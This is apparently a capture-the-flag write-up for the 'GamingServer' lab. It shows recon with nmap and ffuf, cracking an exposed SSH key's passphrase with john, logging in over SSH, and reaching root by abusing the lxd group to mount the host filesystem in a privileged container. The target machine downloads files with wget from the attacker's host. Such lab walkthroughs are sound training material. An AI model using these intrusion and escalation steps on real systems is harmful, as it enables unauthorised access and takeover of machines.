# GamingServer - Writeup

## Reconissance

Started by recon, to find the open ports in the machine.

```
◄ 0s ◎ nmap -sC -sV -p- --min-rate 1000 10.48.167.52 -o nmap-scan.txt                                                                                         □ THM-lockin/GamingServer 16:41
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-18 16:46 +0530
Nmap scan report for 10.48.167.52
Host is up (0.27s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 34:0e:fe:06:12:67:3e:a4:eb:ab:7a:c4:81:6d:fe:a9 (RSA)
|   256 49:61:1e:f4:52:6e:7b:29:98:db:30:2d:16:ed:f4:8b (ECDSA)
|_  256 b8:60:c4:5b:b7:b2:d0:23:a0:c7:56:59:5c:63:1e:c4 (ED25519)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: House of danak
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 109.15 seconds
                                                                                                                                                                                             
◄ 1m49s ◎
```

## Enumeration

We have a http port open so went to the website nothing there so I check `/robots.txt`.

In `robots.txt` I found an endpoint `/uploads/`

<img width="438" height="190" alt="image" src="https://github.com/user-attachments/assets/ac5b1fb5-5ade-4ec2-bace-3cc55eca9cb8" />

In that I found 3 files present in it.
- `dict.lst`: looks like a wordlist, might be useful for password fuzzing
- `manifesto.txt`: a note
- `meme.jpg`: might hide some details inside it

And then I parallely did fuzzing to find more endpoints where I found an endpoint `/secret`

```
◄ 0s ○ ffuf -u http://10.48.167.52/FUZZ -w /usr/share/wordlists/dirb/common.txt                                                                               □ THM-lockin/GamingServer 17:52

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.3.0
________________________________________________

 :: Method           : GET
 :: URL              : http://10.48.167.52/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/dirb/common.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

                        [Status: 200, Size: 2762, Words: 241, Lines: 78, Duration: 2653ms]
.htpasswd               [Status: 403, Size: 277, Words: 20, Lines: 10, Duration: 2655ms]
.hta                    [Status: 403, Size: 277, Words: 20, Lines: 10, Duration: 3468ms]
.htaccess               [Status: 403, Size: 277, Words: 20, Lines: 10, Duration: 4523ms]
index.html              [Status: 200, Size: 2762, Words: 241, Lines: 78, Duration: 435ms]
robots.txt              [Status: 200, Size: 33, Words: 3, Lines: 4, Duration: 98ms]
secret                  [Status: 301, Size: 313, Words: 20, Lines: 10, Duration: 78ms]
server-status           [Status: 403, Size: 277, Words: 20, Lines: 10, Duration: 127ms]
uploads                 [Status: 301, Size: 314, Words: 20, Lines: 10, Duration: 115ms]
:: Progress: [4614/4614] :: Job [1/1] :: 376 req/sec :: Duration: [0:00:18] :: Errors: 0 ::
                                                                                                                                                                                             
◄ 18s ◎
```

Went to `/secrets` and it had a `secretKey` file which has the private key. So now lets use the wordlist and check whether it can crack the passphrase.

## Initial Foothold

First I converted the private key to its has using `ssh2john` and then used `john` to crack it using the wordlist file we retrieved in `/uplads/`

```
◄ 0s ◎ john id_rsa.hash --wordlist=dict.lst                                                                                                                   □ THM-lockin/GamingServer 18:06
Using default input encoding: UTF-8
Loaded 1 password hash (SSH, SSH private key [MD5/bcrypt-pbkdf/[3]DES/AES 32/64])
Cost 1 (KDF/cipher [0:MD5/AES 1:MD5/[3]DES 2:bcrypt-pbkdf/AES]) is 0 for all loaded hashes
Cost 2 (iteration count) is 1 for all loaded hashes
Will run 12 OpenMP threads
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
letmein          (id_rsa)     
1g 0:00:00:00 DONE (2026-12-18 18:06) 100.0g/s 22200p/s 22200c/s 22200C/s 2003..starwars
Use the "--show" option to display all of the cracked passwords reliably
Session completed
                                                                                                                                                                                             
◄ 1s ◎
```

Now we got the password but still we need the username, I searched the files in `/uploads` nothing there, but on reading the `index.html` source code I found this specific line

```
</body>
<!-- john, please add some actual content to the site! lorem ipsum is horrible to look at. -->
</html>
```

So the username is `john`, so I used this to login through ssh, and got the user flag.

```
◄ 0s ◎ ssh -i id_rsa john@10.49.145.246                                                                                                                       □ THM-lockin/GamingServer 00:25
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Enter passphrase for key 'id_rsa': 
Welcome to Ubuntu 18.04.4 LTS (GNU/Linux 4.15.0-76-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Fri Dec 18 19:00:31 UTC 2026

  System load:  0.0               Processes:           97
  Usage of /:   41.1% of 9.78GB   Users logged in:     0
  Memory usage: 8%                IP address for eth0: 10.49.145.246
  Swap usage:   0%


0 packages can be updated.
0 updates are security updates.


Last login: Mon Jul 27 20:17:26 2020 from 10.8.5.10
john@exploitable:~$ ls
user.txt
john@exploitable:~$ cat user.txt
**[REDACTED]**
john@exploitable:~$
```

## Privilege Escalation

Now I looked for methods for privilege escalation, so I tried for `getcap` to find linux capabilities, but nothing useful.

```
john@exploitable:~$ getcap -r / 2>/dev/null
/usr/bin/mtr-packet = cap_net_raw+ep
john@exploitable:~$ echo "1 check-support feature version" | mtr-packet
1 feature-support support 0.92
john@exploitable:~$ 
```

Now I tried `id` command to check for groups with unauthorized access, where a `lxd` group present.

```
john@exploitable:~$ id
uid=1000(john) gid=1000(john) groups=1000(john),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd)
```

So I checked GTFO Bins for access to root.

So here we are creating a privileged container and using it to gain root access.

First we need to build a local image so I have cloned this `https://github.com/saghul/lxd-alpine-builder` via git clone and started the python http server so that I can download the image to the machine.

```
john@exploitable:~$ wget http://192.168.132.11:80/alpine-v3.13-x86_64-20210218_0139.tar.gz
--2026-12-19 10:09:42--  http://192.168.132.11/alpine-v3.13-x86_64-20210218_0139.tar.gz
Connecting to 192.168.132.11:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 3259593 (3.1M) [application/gzip]
Saving to: ‘alpine-v3.13-x86_64-20210218_0139.tar.gz’

alpine-v3.13-x86_64-20210218_0139.tar.gz        100%[====================================================================================================>]   3.11M   587KB/s    in 5.4s    

2026-12-19 10:09:48 (585 KB/s) - ‘alpine-v3.13-x86_64-20210218_0139.tar.gz’ saved [3259593/3259593]

john@exploitable:~$ wget http://192.168.132.11:80/alpine-v3.25-i686-20261219_1538.tar.gz  
--2026-12-19 10:09:55--  http://192.168.132.11/alpine-v3.25-i686-20261219_1538.tar.gz
Connecting to 192.168.132.11:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 4022349 (3.8M) [application/gzip]
Saving to: ‘alpine-v3.25-i686-20261219_1538.tar.gz’

alpine-v3.25-i686-20261219_1538.tar.gz          100%[====================================================================================================>]   3.84M   669KB/s    in 6.1s    

2026-12-19 10:10:01 (646 KB/s) - ‘alpine-v3.25-i686-20261219_1538.tar.gz’ saved [4022349/4022349]
john@exploitable:~$ wget http://192.168.132.11:80/build-alpine                          
--2026-12-19 10:10:06--  http://192.168.132.11/build-alpine
Connecting to 192.168.132.11:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 8064 (7.9K) [application/octet-stream]
Saving to: ‘build-alpine’

build-alpine                                    100%[====================================================================================================>]   7.88K  --.-KB/s    in 0.009s  

2026-12-19 10:10:06 (866 KB/s) - ‘build-alpine’ saved [8064/8064]
```

Here we are basically importing the image and then creating a privileged container and mounting the host filesystem and strating the container and starting a shell so that it spawns as root.

```
john@exploitable:~$ lxc image import ./alpine*.tar.gz --alias x
Image imported with fingerprint: 3407a53a9ff1ac077d8fee7959922f3431fec348e85f3776d31cf3f8820ad334
john@exploitable:~$ lxc init x x -c security.privileged=true
Creating x
john@exploitable:~$ lxc config device add x x disk source=/ path=/mnt/ recursive=true
Device x added to x
john@exploitable:~$ lxc start x
john@exploitable:~$ lxc exec x /bin/sh
~ # whoami
root
~ # cd /root
~ # ls
~ # ls -la
total 12
drwx------    2 root     root          4096 Dec 19 10:10 .
drwxr-xr-x   21 root     root          4096 Dec 19 10:10 ..
-rw-------    1 root     root            26 Dec 19 10:11 .ash_history
~ # cat .ash_history 
whoami
cd /root
ls
ls -la
cat .ash_history 
~ # cd /mnt/root
/mnt/root # ls
root.txt
/mnt/root # cat root.txt 
**[REDACTED]**
/mnt/root # 
```
